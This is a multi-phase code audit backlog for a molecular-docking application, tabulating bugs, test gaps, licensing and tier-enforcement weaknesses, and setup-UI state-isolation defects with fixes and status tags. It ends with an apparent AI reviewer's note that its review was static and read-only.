| P3-011 [FIXED v2026-07-07 — Tier 2 B2] | **Medium** | Vendor | Test coverage | `run_lock.py`: only acquire/release/stale tests (`test_run_lock.py`); no concurrent acquire, station isolation, or `sync_session_pipeline_from_lock`. | Add multi-process lock contention tests. | `tests/test_run_lock.py` | (self) |
| P3-012 `[FIXED v2026-07-09 — Batch 26]` | **Medium** | Vendor | Test coverage | `cache_manager.py`: no tests for CSV row removal, docked-pose globs, or `find_archivable_results` completeness (`test_cache_manager.py` covers SDF delete + archive only). | Add tests for `remove_csv_row`, pose glob, concurrent archive safety. | `tests/test_cache_manager.py`, `workflow/cache_manager.py:104-166` | (self) |
| P3-013 [FIXED v2026-07-07 — Tier 2 B11] | **Medium** | Vendor | Test coverage | `pre_dock_filter.py`: only warfarin PAINS bypass tested (`test_pre_dock_filter.py`); no SA rejection, invalid SMILES, or `skip_pains=False`. | Add SA-over-max and invalid-SMILES cases. | `tests/test_pre_dock_filter.py`, `workflow/pre_dock_filter.py:31-46` | (self) |
| P3-014 `[FIXED v2026-07-09 — Batch 26]` | **Low** | Vendor | Test coverage | `run_defaults.py` / `dry_run.py` / `cancel.py`: minimal coverage (`test_dry_run_tier.py`, `test_module_coverage.py` for cancel); no tests for `merge_run_defaults()` or `validate_pipeline_config_file()`. | Add unit tests for default merge and config-file wrapper. | `pipeline/run_defaults.py:46-57`, `pipeline/dry_run.py:316-322`, `tests/test_dry_run_tier.py` | (self) |
| P3-015 `[ALREADY OK — verified 2026-07-09]` | **Low** | Vendor | Run manager | `upsert_run_record()` only on successful completion path (`orchestrator.py:725-734`); crashed/orphan runs absent from workspace DB unless manually marked. | Upsert `in_progress` at start and terminal status in `finalize_run_manifest()`. | `orchestrator.py:309,725-734`, `workflow/run_manager.py:137-164` | Yes — DB reflects failed orphan |
| P3-016 [FIXED v2026-07-07 — Tier 2 B1] | **Low** | Vendor | Dry-run | Ensemble branch skips per-member grid/metal validation when members configured (`dry_run.py:177-181` `continue` after flex check on primary PDB only). Risk of late runtime failure, not silent wrong scores. | Validate grid box and metals for each ensemble member before `continue`. | `pipeline/dry_run.py:177-181,284-292` | Yes — ensemble member grid failure in dry-run |

---

## Phase 3 Top Must-Fix

1. **P3-001** — Non-exclusive run lock; concurrent runs corrupt shared workspace and double-spend compute.
2. **P3-002** — `pre_dock_skips` `NameError` breaks all batch-queue completions (`skip_pre_dock_filter=True`).
3. **P3-003** — `kill -9`/OOM leaves `in_progress` manifests forever; crash tests don’t cover this path.
4. **P3-004** — `A:217` pharmacophore tokens never match PLIP output; documented format fails silently after full docking cost.
5. **P3-005** — Parameter-agnostic caches (ligand name, receptor meta, vina maps) + additive CSV merge can serve stale/wrong results after config changes.

---

## Open Questions

1. **Single-run policy:** Is one active pipeline per station a hard product requirement? If yes, should API, batch, and cloud workers share the same lock file or a DB-backed lease?
2. **Orphan recovery:** Should startup (UI/API) automatically sweep `in_progress` manifests older than N minutes / tied to dead PIDs, or leave repair to operators via `mark_run_failed()`?
3. **Pharmacophore UX:** Should `required_hbond_residues` accept `A:217`, `ASP217`, or resnum-only — and should dry-run validate token matchability against a sample PLIP row?
4. **Cache invalidation contract:** When box/exhaustiveness/scoring engine changes, should the product auto-switch to `replace_run`, force-recompute maps, or prompt the user?
5. **Batch pre-dock:** Batch pre-filters once then sets `skip_pre_dock_filter=True` per item (`queue_runner.py:123,190`) — is per-ligand re-filter intentionally skipped for performance, accepting P3-002 as the only blocker?
6. **Cross-station concurrency:** Separate workspaces allow parallel runs on different stations on one host — is that supported for GPU pinning, or should host-level CPU/GPU caps exist outside this layer?

---

### Summary by audit dimension

| Dimension | Headline |
|---|---|
| **Bugs** | P3-002 (batch `NameError`), P3-004 (`A:217` pharmacophore mismatch) confirmed in code/tests. |
| **Reliability** | P3-001 concurrent runs; P3-003 zombie manifests on hard kill; lock advisory only. |
| **Test gaps** | Crash manifest tests don’t match kill -9 reality; lock/cache/pre_dock/duplicate_ligands undertested. |
| **Performance** | P3-007 filter-after-expand; P3-008 duplicate SMILES; complexity estimate is task-count only (UI). |

# Phase 4 Audit — Licensing & Tier Enforcement

Scope: tagged files + grep of `src/` for calls into `src/docking_pro/licensing/`. Dimensions: licensing/commercial, security/compliance, bugs/regressions.

---

## Pro/Enterprise Feature Matrix & Enforcement

| Feature | Tier (per `tier_manager.py` / README) | Compute gate | Display/export gate | Gap? |
|---------|----------------------------------------|--------------|---------------------|------|
| **GNINA rescoring** | Pro | `gnina_engine.py:164,288` `require_pro`; `orchestrator` routes via `docking_engine.py:793`; `dry_run.py:205-207` | UI radio gated `app.py:1220`; export strips CNN cols `report_export.py:87-88,120-125` | Compute blocked on Academic; stale CSV on disk may still contain CNN cols |
| **P2Rank pockets** | Pro | `pocket_detection.py:268-276` engine allowlist + `227` `require_pro` | UI radio `app.py:657-667` | Compute blocked |
| **Covalent docking** | Pro | `orchestrator.py:430-431` `require_pro`; `dry_run.py:212-215` | UI `library_tables.py:20`, `receptor_input.py:177` | Compute blocked; `covalent_engine.py` has no direct tier check (relies on orchestrator) |
| **Ensemble docking** | Pro | `orchestrator.py:448-449` `require_pro`; `dry_run.py:260-261` | UI `receptor_input.py:200` | Compute blocked; **`max_ensemble_frames` limit never enforced** (grep: only in `tier_manager.py`) |
| **Tautomer enumeration** | Pro | `orchestrator.py:261` (skipped silently if disabled); `dry_run.py:208-209` | UI `app.py:1345,1675` | Dry-run catches; run without dry-run silently skips expansion on Academic |
| **Stereoisomer enumeration** | Pro | **None in pipeline** — UI tool only `app.py:1647-1673` | UI gate only | Manual SMILES entry bypasses Pro enumerator (not Pro compute) |
| **ADMET dashboard** | Pro | `orchestrator.py:356-427` compute gated; stale file deleted on Academic run `356-369` | `admet_dashboard.py:18`, `report_export.py:85-86`, `publication_plots.py:102` | Export filtered; stale `admet_profile.csv` may persist until next run |
| **Run comparison** | Pro | None (reads existing runs) | `run_comparison.py:39` | Run data exists for all tiers; UI hidden on Academic |
| **Run history scope** | Pro | Runs archived regardless of tier | `results_scope.py:15`, `app.py:337,2292` | Same as above |
| **PDF embedded figures** | Pro | N/A | `pdf_export.py:112` | Base PDF (summary table, ADMET header) available on all tiers |
| **Methods paragraph export** | Undocumented tier (available all tiers) | N/A | `methods_export.py:37-42` — **no tier check** | Can export GNINA methods text from config on Academic |
| **REST API** | Pro | POST `/jobs`, `/jobs/dry-run` → 403 `server.py:539-552` | Compose profile gated by tier in `start.sh` | GET `/jobs/{id}/results*` only checks API key, not tier `594-655` |
| **Cloud batch (Slurm/AWS)** | Enterprise | `job_submitter.py:110` `require_enterprise` | UI `app.py:1393`, `batch_run.py:172` | Compute blocked on Academic |
| **Audit trail** | Enterprise | `orchestrator.py:725-726` write gated | UI `app.py:2250` | Compute blocked on Academic |
| **Team workspace** | Enterprise | `upsert_run_record` only with audit `orchestrator.py:727-734` | Team DB UI gated `app.py:2250-2289`; **station zip import/export ungated** `app.py:2212-2247` | Enterprise feature partially unenforced |
| **PLIP pose limit** (1 vs 3) | Academic/Pro limits | `orchestrator.py:315,596`; `plip_backfill.py:97` | `upgrade_panel.py:43` | Enforced at compute |
| **Batch queue size** | Warn only (`complexity_panel.py:10` threshold=100) | **No hard limit** in `queue_runner.py` | Warning UI only | Documented limit absent from `config/default.yaml` / `DUAL_TRACK.md` |

`config/default.yaml` defaults are Academic-safe (`scoring_engine: vina`, `docking_mode: standard`, `ensemble_enabled: false`, `tautomer_enum: false`). `docs/DUAL_TRACK.md` documents tier env vars and API tier requirement, not per-feature matrix (README carries that).

---

## Trust Model: `DOCKING_PRO_TIER` & License Validation

| Mode | Behavior |
|------|----------|
| **Dev / non-production** (`DOCKING_PRO_USE_PREBUILT`≠true, `DOCKING_PRO_DEPLOY`≠customer) | `DOCKING_PRO_TIER` env alone grants Pro/Enterprise — **honor system** (`tier_manager.py:125-131`) |
| **Production/customer** | Without valid `DOCKING_PRO_LICENSE_KEY`, `resolve_tier()` **always returns Academic** (`125-126`); Pro/Enterprise env alone ignored |
| **License key present** | HMAC-SHA256 signed with `DOCKING_PRO_LICENSE_SECRET` (`license_manager.py:76-109`); **license tier overrides env** (`test_license_manager.py:23-27`) |
| **Startup enforcement** | `enforce_production_deploy()` in UI `app.py:118-128`, API `server.py:442`, orchestrator `orchestrator.py:217-219` |
| **Mid-run re-check** | `get_tier_manager()` re-reads env each call (no cache); GNINA re-checks per invocation — expiry mid-run can fail partway through multi-ligand GNINA jobs |
| **Invalid/expired key** | `verify_license()` → `None` (`104-105`); **`enforce_production_deploy()` raises even for Academic tier if any invalid key string is present** (`69-72`) — fail-closed boot blocker |
| **Missing key, tier=academic** | Boots OK in production (`test_customer_deploy_boot.py:20-24`) |

**Commercial verdict:** Production customer path is reasonably protected when `DOCKING_PRO_DEPLOY=customer` + unique secret + valid key. Dev/default compose remains fully bypassable via env — **Critical gap** if customers run non-customer compose or vendor ships default secret.

---

## `tier_manager` vs `license_manager` Consistency

- No stale tier cache: `get_tier_manager()` → `TierManager.from_env()` every call (`tier_manager.py:182-183`).
- `tier.py` is a thin delegate — no divergence.
- `license_manager` imports `ProductTier` from `tier_manager`; circular import resolved lazily in `resolve_tier()` — no invalidation race observed.
- Minor semantic mismatch: `enforce_production_deploy()` reads raw `DOCKING_PRO_TIER` env (`59-67`), while runtime tier may come from license key (`112-121`) — boot checks env label, runtime uses license.

---

## Findings Table

| ID | Severity | Audience | Area | Finding | Fix (1–2 sentences) | Files | Test to add? |
|----|----------|----------|------|---------|---------------------|-------|--------------|
| P4-001 [FIXED v2026-07-07 — Section A Batch 3 / Batch 14 H-06 / Batch 20] | **Critical** | Both | Licensing / commercial | Non-production deployments honor `DOCKING_PRO_TIER=pro\|enterprise` with no license validation (`tier_manager.py:125-131`). Any user with shell/docker access gets full Pro compute. | Ship customer bundles only via `docker-compose.customer.yml` with `DOCKING_PRO_DEPLOY=customer`, and consider enforcing license checks whenever `DOCKING_PRO_USE_PREBUILT=true`. | `tier_manager.py:112-131`, `license_manager.py:20-24`, `docker-compose.yml` vs `docker-compose.customer.yml:17` | Yes — integration test that prebuilt without `DOCKING_PRO_DEPLOY` still cannot grant Pro without key |
| P4-002 [ALREADY OK — verified 2026-07-07 — Batch 21] | **Critical** | Vendor | Security / compliance | **ALREADY OK (re-audited Batch 21)** — `enforce_production_deploy()` now unconditionally fails boot whenever `is_production_deploy()` is true and the effective secret is empty or still equals `_DEFAULT_LICENSE_SECRET`, even if a customer explicitly re-set it to the literal default; see "Batch 21" section near end of file for evidence and the confirmed regression test. Original finding text (historical): Default `DOCKING_PRO_LICENSE_SECRET` is hardcoded (`license_manager.py:13-17`). If shipped unchanged, customers can forge Pro/Enterprise keys with `generate_license_key()`. | Never ship images/bundles with default secret; fail boot in production if secret matches default (partially done `49-58`). | `license_manager.py:13-37`, `scripts/generate-customer-license.sh` | Yes — test that production + default secret always raises |
| P4-003 [FIXED v2026-07-07 — Section A Batch 3 / Batch 20] | **High** | Customer | Bugs / regressions | **Confirmed bug:** Any non-empty invalid/expired `DOCKING_PRO_LICENSE_KEY` blocks startup for **all** tiers, including Academic (`enforce_production_deploy()` `69-72`), even when user downgraded to Academic. | Only reject invalid keys when env tier is Pro/Enterprise or when a valid key was previously required; ignore/remove stale keys for Academic boot. | `license_manager.py:59-73`, `CUSTOMER_INSTALL.md:63` | Yes — `test_expired_license_allows_academic_boot` |
| P4-004 [FIXED v2026-07-07 — Tier 2 B4 / Batch 20] | **High** | Customer | Licensing / commercial | Production Pro/Enterprise requires vendor key (`enforce_production_deploy` `61-67`), but **valid license tier overrides env** — customer cannot self-downgrade to Academic while key remains in `.env` (`resolve_tier` `115-121`). | Document that removing `DOCKING_PRO_LICENSE_KEY` is required to return to Academic; optionally add explicit downgrade flag. | `tier_manager.py:115-121`, `docs/DUAL_TRACK.md:54-57` | Yes — document + test downgrade path |
| P4-005 [FIXED v2026-07-07 — Tier 2 B4] | **Medium** | Customer | Bugs / regressions | **Academic tier can export/describe Pro GNINA in methods paragraph** when `docking_params.scoring_engine=gnina` in saved config — no tier check in `build_methods_paragraph()` (`37-42`). Text export only, not compute. | Gate methods text on `Feature.GNINA` or force Vina wording on Academic tier. | `methods_export.py:36-44`, `app.py:2201-2209` | Yes |
| P4-006 [FIXED v2026-07-07 — Tier 2 B4 / Batch 20] | **Medium** | Customer | Bugs / regressions | **Academic tier can read Pro GNINA scores from raw `*_screening_results.csv`** on disk after tier downgrade or Pro→Academic migration — export layer strips columns (`report_export.py:120-125`) but artifact files are not redacted. | On tier downgrade or Academic run start, strip `best_cnn_*` columns from screening CSVs or reject reads without Pro tier. | `report_export.py:92-125`, `gnina_engine.py:309-361`, `workflow/results_policy.py` | Yes |
| P4-007 [FIXED v2026-07-07 — Tier 2 B4 / Batch 20] | **Medium** | Customer | Bugs / regressions | **Academic tier can read stale `results/admet_profile.csv`** if a prior Pro run created it and no new pipeline run occurred — orchestrator deletes only on run (`orchestrator.py:364-369`); export hides columns but raw CSV remains. | Delete or redact ADMET CSV on Academic boot/session start, not only at pipeline entry. | `orchestrator.py:352-369`, `test_tier_ab_fixes.py:60-118` | Yes — boot-time stale ADMET purge |
| P4-008 [ALREADY OK — verified 2026-07-07] | **Medium** | Customer | Bugs / regressions | API `GET /jobs/{id}/results/screening` returns **unfiltered** CSV rows including GNINA columns (`server.py:108-134,642-662`) — no tier-based column redaction. Mitigated because POST requires Pro, but GET does not re-check `Feature.REST_API`. | Apply same redaction as `build_export_dataframe()` or require Pro tier on all job result endpoints. | `api/server.py:108-138,642-662` | Yes — academic-tier GET screening test |
| P4-009 [FIXED v2026-07-07 — Tier 2 B4 / Batch 20] | **Medium** | Vendor | Licensing / commercial | `Feature.TEAM_WORKSPACE` is declared Enterprise (`tier_manager.py:30,53`) but **station zip export/import is available on all tiers** (`app.py:2212-2247`) with no `is_feature_enabled` check. | Gate station zip UI and `export_station_zip`/`import_station_zip` on `Feature.TEAM_WORKSPACE` or `Feature.AUDIT_TRAIL`. | `app.py:2212-2247`, `workflow/station_io.py:40-67` | Yes |
| P4-010 [FIXED v2026-07-07 — Tier 2 B4 / Batch 20] | **Medium** | Vendor | Bugs / regressions | `TierLimits.max_ensemble_frames` (Academic=0, Pro=20) is **never enforced** in pipeline/dry-run — only `ensemble_enabled` Pro gate exists. Pro users can run >20 frames. | Validate `len(ensemble_members) <= get_limits().max_ensemble_frames` in `dry_run.py` and orchestrator. | `tier_manager.py:75,83,91`, `dry_run.py:257-283`, `orchestrator.py:456-462` | Yes |
| P4-011 | **Low** | Vendor | Bugs / regressions | Batch queue has **no tier-based size cap** — only UI warning at 100 tasks (`complexity_panel.py:10,48`). `queue_runner.py` accepts arbitrary CSV size. | Enforce Academic/Pro queue limits in `run_batch_queue()` if product policy requires it. | `batch/queue_runner.py:104-133`, `complexity_panel.py:10-48` | Optional |
| P4-012 [FIXED v2026-07-07 — Tier 2 B4; CLI gap closed Batch 25] | **Low** | Customer | Bugs / regressions | UI **Run** does not require prior dry-run validation (`app.py:1942-1961`); orchestrator skips `validate_pipeline_config` except `dry_run=True` (`orchestrator.py:282-293`). Tier violations fail at compute with `PermissionError`, not pre-flight UX error. | Call `validate_pipeline_config` before every `run_pipeline` invocation (UI subprocess + batch + API). | `app.py:1942-1961`, `orchestrator.py:282-293`, `batch/queue_runner.py:192` | Yes |
| P4-013 [FIXED v2026-07-07 — Tier 2 B13] | **Low** | Both | Licensing / commercial | `biotech`/`premium` are Pro aliases (`tier_manager.py:106,129-130`) but marketed as separate tier names in `.env.example:3-4` — documentation drift vs three-tier enum. | Align docs to three tiers with alias note. | `.env.example:3-4`, `tier_manager.py:10-13`, `docs/DUAL_TRACK.md:56` | No |
| P4-014 [FIXED v2026-07-07 — Tier 2 B5 / Batch 19] | **Low** | Vendor | Security / compliance | Pro/Enterprise API warns but does not require `DOCKING_PRO_API_KEY` in dev (`server.py:445-450`); production auto-requires key (`162-163`). Dev Pro API can expose job endpoints without auth. | Default `DOCKING_PRO_API_REQUIRE_KEY=1` for all Pro API starts, or bind API to localhost only in dev. | `api/server.py:150-174,445-450`, `.env.example:27-28` | Yes |
| P4-015 `[WONTFIX — Academic basic PDF intentional policy]` | **Low** | Customer | Bugs / regressions | **PDF base report** (summary + table + ADMET header) exports on Academic tier; only **embedded figures** are Pro-gated (`pdf_export.py:112`). ADMET section uses filtered export DF — empty on Academic unless stale data. | Clarify in product docs which PDF sections are tier-specific; optionally gate full PDF on Pro. | `pdf_export.py:64-176`, `export_panel.py:61-78` | Optional |
| P4-016 `[WONTFIX — air-gap unbound keys accepted]` | **Low** | Vendor | Bugs / regressions | License keys are **not bound** to customer/host — any valid HMAC key works on any install (`verify_license` `84-109`). Acceptable for offline air-gap; weak against key sharing. | Consider optional deployment fingerprint in payload if key sharing is a concern. | `license_manager.py:76-109` | Optional |
| P4-017 `[ALREADY OK — verified 2026-07-09]` | **Low** | Vendor | Bugs / regressions | `get_tier_manager()` re-resolves tier on every call — license expiry mid-run can change behavior between pipeline phases (e.g., GNINA ligand N fails after N-1 succeeded). | Snapshot tier at run start in orchestrator and pass through run context. | `tier_manager.py:182-183`, `orchestrator.py:260`, `gnina_engine.py:164` | Optional |
| P4-018 `[WONTFIX — FS run history retained; UI Pro-gated]` | **Low** | Customer | Bugs / regressions | **Run history / comparison** data is written for all tiers; Academic users lose UI but runs remain in `runs/` — accessible via filesystem or future API extension. | Accept as policy or redact run metadata on Academic. | `run_manager.py:240`, `results_scope.py:15`, `run_comparison.py:39` | Optional |

---

## Phase 4 Top Must-Fix (max 5)

1. **P4-001** — Honor-system Pro/Enterprise via env in non-customer deployments (commercial bypass).
2. **P4-002** — Default license signing secret enables customer key forgery if not rotated.
3. **P4-003** — Invalid/expired license key blocks Academic boot (confirmed regression).
4. **P4-006 + P4-007** — Pro artifacts persist in results files after tier downgrade; Academic users can read GNINA/ADMET from disk outside export redaction.
5. **P4-009 + P4-010** — Enterprise team workspace and ensemble frame limits declared but not enforced.

---

## Open Questions

1. Is dev/non-customer compose intentionally unrestricted for internal QA, or should **`DOCKING_PRO_USE_PREBUILT=true` alone** trigger production license rules without requiring `DOCKING_PRO_DEPLOY=customer`?
2. Should **methods paragraph** and **base PDF** be Pro-tier exports, or is only GNINA compute + embedded PDF figures meant to be gated?
3. What is the intended **batch queue size limit** per tier (if any)? It is not in `config/default.yaml`, `TierLimits`, or `DUAL_TRACK.md`.
4. Should a **stale expired Pro license key** auto-clear on Academic downgrade, or should vendors instruct customers to remove the line manually?
5. Is **station zip collaboration** intentionally available on Academic (de facto team sharing), or should it be Enterprise-only per `Feature.TEAM_WORKSPACE`?
6. Should **license tier** or **env tier** win when they disagree at boot time for `enforce_production_deploy()` checks?

---

## Test Coverage Notes (tagged tests)

- Strong: tier resolution, limits, aliases (`test_tier_manager.py`), license verify/prefer-key (`test_license_manager.py`), GNINA/covalent/ensemble dry-run gates (`test_dry_run_tier.py`), production boot (`test_customer_deploy_boot.py`), stale ADMET removal on Academic run (`test_tier_ab_fixes.py:60-118`), API Academic 403 on submit (`test_api_server.py:95-109`).
- Gaps vs findings: expired-key Academic boot, methods export tier gate, API screening redaction, `max_ensemble_frames`, team workspace zip gate, non-customer prebuilt bypass.

# Phase 5 Audit — Setup UI (install → station → targets/ligands → dry-run)

Read-only review of tagged files only. Findings prefixed **BUG:** = confirmed defect; **RISK:** = likely issue or UX gap without a single repro path in tagged code.

---

| ID | Severity | Audience | Area | Finding | Fix (1–2 sentences) | Files | Test to add? |
|---|---|---|---|---|---|---|---|
| P5-001 [FIXED v2026-07-07 — Section A Batch 6] | Critical | Customer | Station switch / run settings | **BUG:** Sidebar run controls (`project_name`, `exhaustiveness`, GNINA, workflow toggles, etc.) have no `station_key()`; Streamlit widget state survives station changes. Dry-run and Start Docking call `_persist_run_config()` first (app.py ~1908–1948), so Station A’s sidebar values can be written into Station B’s `config_master.yaml`. Dirty-state warning mitigates visibility but not the write path. | Prefix every sidebar run-setting widget with `station_key(active_station, …)`, or in `_load_station_into_session()` clear/rebind all sidebar widget keys on switch. | `app.py` 1140–1416, 1908–1948; `station_selector.py` 19–36 | Yes — integration test simulating two stations with different exhaustiveness, switch, dry-run, assert disk config unchanged for station B |
| P5-002 [FIXED v2026-07-07 — Section A Batch 6] | High | Customer | Grid override / receptor input | **BUG:** `render_receptor_input()` widgets (chain mode, PDB fields, ensemble ZIP, etc.) use implicit Streamlit keys. Changing the “Target” selectbox in grid override still shows the previous target’s widget values; Apply can save wrong chains/native ligand to the newly selected target. | Pass `station_key(station_id, f"receptor_{target_name}_…")` into every widget in `render_receptor_input()`, or remount the block when target changes. | `receptor_input.py` 25–229; `app.py` 723–727 | Yes — widget-state test: two targets with different chains, switch target, assert displayed chain matches `existing` |
| P5-003 [FIXED v2026-07-07 — Section A Batch 6] | High | Customer | Session isolation | **BUG:** `test_station_widget_isolation.py` only asserts `station_key()` string formatting; it does not cover real UI keys. Many setup widgets are global: `pockets_{target}`, `selected_pocket_{target}`, `last_validation`, `_batch_csv_path`, `ligand_csv_legacy`, `ligand_structure_library`, stereo/tautomer keys, `complexity_cloud_offload_toggle`, `batch_cloud_backend`. Same target name across stations shares pocket/validation/upload state. | Scope session keys with `station_key(station_id, …)` (or clear listed keys in `_load_station_into_session`). Extend isolation tests to match app key usage. | `session_keys.py` 6–9; `station_selector.py` 19–36; `app.py` 685–746, 811–815, 1717–1741; `complexity_panel.py` 67–78; `tests/test_station_widget_isolation.py` 6–12 | Yes — replace string-only tests with a registry of keys that must be station-prefixed |
| P5-004 [FIXED v2026-07-07 — Section A Batch 6] | Medium | Customer | Onboarding checklist | **BUG:** Checklist step “Run validation or dry-run” uses global `st.session_state["dry_run_passed"]` (onboarding.py:27), while Run tab uses per-station `read_dry_run_passed(active_station)` (app.py:1801–1802). After a passed dry-run on Station A, switching to Station B can still show step 6 complete. | Use `read_dry_run_passed(active_station)` (and clear session flag on station switch). | `onboarding.py` 27, 35; `app.py` 1926–1931; `config_utils.py` 43–44 | Yes — dry-run pass on station A, switch to B, assert checklist step 6 incomplete |
| P5-005 [FIXED v2026-07-07 — Section A Batch 6] | Medium | Customer | Target validation UI | **BUG:** `last_validation` / `last_validation_text` are global (app.py:811–812). Setup “Validate target setup” can show Station A’s PASS/FAIL for the same target name on Station B. | Store validation cache under `station_key(station_id, "last_validation")` or include `station_id` in cache lookup. | `app.py` 811–829 | Yes — validate on station A, switch B, same target name, assert no stale banner |
| P5-006 [FIXED v2026-07-07 — Section A Batch 6] | Medium | Customer | Batch CSV upload | **BUG:** `_batch_csv_path` is written once and reused (ligand_input.py:149–157). Re-uploading a different CSV without importing parses the first temp file; key `ligand_csv_legacy` is also not station-scoped. | Rewrite temp file on every upload (or hash content), use `station_key` for uploader key, pop path on station switch. | `ligand_input.py` 130–157; `app.py` 1717–1734 | Yes — upload CSV1 then CSV2, assert parse reflects CSV2 |
| P5-007 `[ALREADY OK — verified 2026-07-09]` | Medium | Customer | Dry-run UX / help | **RISK:** Help text says run settings save “when validation passes” (`help_text.py`:162–164), but dry-run always calls `_persist_run_config()` before validation (app.py:1908–1909), including on failure. Users may think failed dry-runs did not persist sidebar changes. | Align copy with behavior, or only persist after `result.ok`. | `help_text.py` 162–164; `app.py` 1908–1932 | Optional — assert failed dry-run does/does not mutate disk per product intent |
| P5-008 `[FIXED v2026-07-09 — Batch 25]` | Medium | Customer | Dry-run preview | **RISK:** Dry-run validates config/PDB/grid/tier gates (`dry_run.py`:99–313) but does not preview wall-clock time or cloud cost. Complexity panel shows task count only (`complexity_panel.py`:28–37), not ETA or dollar estimates; ensemble large-screen message is qualitative only (dry_run.py:279–282). | Add rough ETA from `total_tasks × dock_timeout_s / n_cpu`, or label panel “task count only, not runtime/cost”. | `complexity_panel.py` 14–87; `dry_run.py` 279–282; `complexity_estimate.py` 44–70; `app.py` 1783–1790 | Yes — document expected fields on `ComplexityEstimate` if ETA added |
| P5-009 `[FIXED v2026-07-09 — Batch 26]` | Medium | Customer | Tier / onboarding accuracy | **RISK:** `render_tier_comparison_table()` omits Pro features that are gated in setup UI: stereoisomer enum, tautomer enum, run history/comparison, PDF figures, team workspace (`upgrade_panel.py`:22–32 vs `tier_manager.py`:33–54). Sidebar Academic caption is narrower but consistent. | Expand comparison table to match `Feature` enum and setup expanders on Ligands/Setup tabs. | `upgrade_panel.py` 19–32; `tier_manager.py` 16–54; `app.py` 1122–1126, 1646–1677 | Optional — snapshot test of table rows vs enabled features |
| P5-010 [FIXED v2026-07-07 — Batch 17] | Low | Customer | Onboarding wizard | **RISK:** `_show_onboarding_wizard` is `pop()`’d once (onboarding.py:62). Browser refresh after station creation drops the flag and skips demo vs empty choice permanently. | Persist wizard state per station on disk or until `_onboarding_complete`. | `onboarding.py` 56–87; `station_selector.py` 64–66 | Yes — create station, simulate missing session flag, wizard should reappear |
| P5-011 `[FIXED v2026-07-09 — Batch 26]` | Low | Customer | Input validation messaging | **RISK:** Malformed SMILES/PDB generally show `st.error(validation.message)` (good). Edge cases expose library internals: `SMILES failed sanitization: {exc}` (`smiles_validator.py`:46), `PDB structure could not be parsed: {exc}` (`pdb_validator.py`:50), CSV/structure paths use `str(exc)` (`ligand_input.py`:103–104, 169–170). No raw traceback in tagged UI paths. | Map known RDKit/BioPython exceptions to fixed user strings; keep details in logs only. | `smiles_validator.py` 43–46; `pdb_validator.py` 49–50; `ligand_input.py` 103–104, 169–170; `receptor_input.py` 63–64 | Yes — assert error strings match allowlist patterns |
| P5-012 `[FIXED v2026-07-09 — Batch 26]` | Low | Customer | RCSB PDB ID mode | **RISK:** Upload path validates via `validate_pdb_file()` (receptor_input.py:62–64); RCSB ID mode has no format check in UI—failures surface at dry-run download (`dry_run.py`:158–167) or target validation. | Add 4-character PDB ID pattern check in `render_receptor_input()` RCSB branch. | `receptor_input.py` 47–53; `dry_run.py` 136–167 | Yes — invalid PDB ID shows inline error before dry-run |
| P5-013 [FIXED v2026-07-07 — Tier 2 B11] | High | Both | Blocking UI states | **BUG:** Corrupt `config_master.yaml` triggers `st.stop()` after error (app.py:150–159)—entire app blocked until manual file fix + refresh; no in-app recovery. `ProductionDeployError` also hard-stops (app.py:122–128). During pipeline run, `st.stop()` in run tab (app.py:1903) prevents Results/Export tab bodies from rendering that rerun. | On load failure, degrade to read-only import/repair flow instead of global stop; move pipeline polling so other tabs still render. | `app.py` 117–128, 150–159, 1877–1903 | Yes — corrupt config fixture: assert sidebar station switch still works |
| P5-014 | Low | Vendor | Test coverage | **RISK:** Tagged tests cover validators minimally (`test_pdb_validation.py`, `test_smiles_validation.py`), save-settings disk split (`test_app_save_settings.py`), import smoke (`test_app_import_smoke.py`), zip safety (`test_station_io.py`). No tagged tests for station switch, dry-run UI, onboarding checklist, complexity panel, or widget isolation beyond `station_key()` strings. | Add Phase 5 integration tests listed above; tier/dry-run logic exists elsewhere but is outside tagged files. | `tests/test_station_widget_isolation.py`; other tagged tests | Yes (meta) |
| P5-015 `[FIXED v2026-07-09 — Batch 26]` | Low | Customer | Onboarding scope | **RISK:** Setup-phase checklist includes post-setup steps 7–8 (docking complete, export) (onboarding.py:36–37), which can confuse users still on Setup/Ligands. | Split checklist into “Setup” vs “After first run” sections for Phase 5 journey. | `onboarding.py` 29–37 | Optional |

---

## Phase 5 Top Must-Fix

1. **P5-001** — Unscoped sidebar widgets + dry-run/run auto-save can corrupt the wrong station’s config (Critical).
2. **P5-002** — Unkeyed `render_receptor_input()` causes wrong target metadata on Apply in grid override (High).
3. **P5-003** — Session keys for pockets, validation, batch upload, complexity offload not station-isolated; tests don’t catch it (High).
4. **P5-013** — `st.stop()` on config load failure and during pipeline run creates hard-block or tab blackout (High).
5. **P5-004** — Onboarding dry-run checkbox lies after station switch (Medium, quick fix).

---

## Open Questions

1. **`_load_station_into_session()` legacy fields** — It still sets `target_name`, `receptor_info`, `single_ligand`, `batch_ligands` (station_selector.py:27–30) but tagged UI reads targets from `master_config` only. Are these dead, or consumed outside tagged files?
2. **Dry-run persist policy** — Should sidebar settings be saved on every dry-run click, only on pass, or never without explicit “Save run settings”?
3. **Onboarding wizard durability** — Should demo vs empty choice survive refresh/new session (per-station marker file)?
4. **Complexity panel intent** — Is task-count sufficient for “dry-run preview,” or is a runtime/cloud-cost estimate a Phase 5 requirement?
5. **Metalloprotein dry-run** — Dry-run errors on metal ions (dry_run.py:196–201) with no Setup-tab pre-check; is blocking at dry-run acceptable for customers?

---

### Confirmed bugs (summary)
P5-013 `[FIXED v2026-07-07 — Tier 2 B11]` (P5-001–P5-006 also fixed 2026-07-07); stale "remaining open" note corrected 2026-07-09

### Risks / opinions (summary)
P5-007 through P5-012, P5-014, P5-015

I completed a static, read-only review of all tagged files (plus light cross-referencing of `paths.py` and `ui/app.py` where the tagged modules' behavior depends on them). I could not execute the test suite in this sandbox (`pandas`/`yaml` aren't installed in the local venv and installing them was correctly blocked as a mutation outside a read-only audit's scope), so all findings below are verified by static code tracing — variable-scope analysis, call-graph grepping, and direct comparison against the tagged tests' actual assertions.

Note: `AUDIT_BACKLOG.md` already contains a prior "Phase 3" section (`P3-001`…`P3-016`) from an earlier pass. I independently re-derived my own findings below rather than trusting that file; several overlap and are re-confirmed here with fresh line citations, and I found additional issues that file did not catch (a live ligand-cache correctness/performance bug, a lock PID-reuse hazard, and a cross-station global-state risk). Per your instruction I did not edit any files.

| ID | Severity | Audience | Area | Finding | Fix (1–2 sentences) | Files | Test to add? |
|---|---|---|---|---|---|---|---|
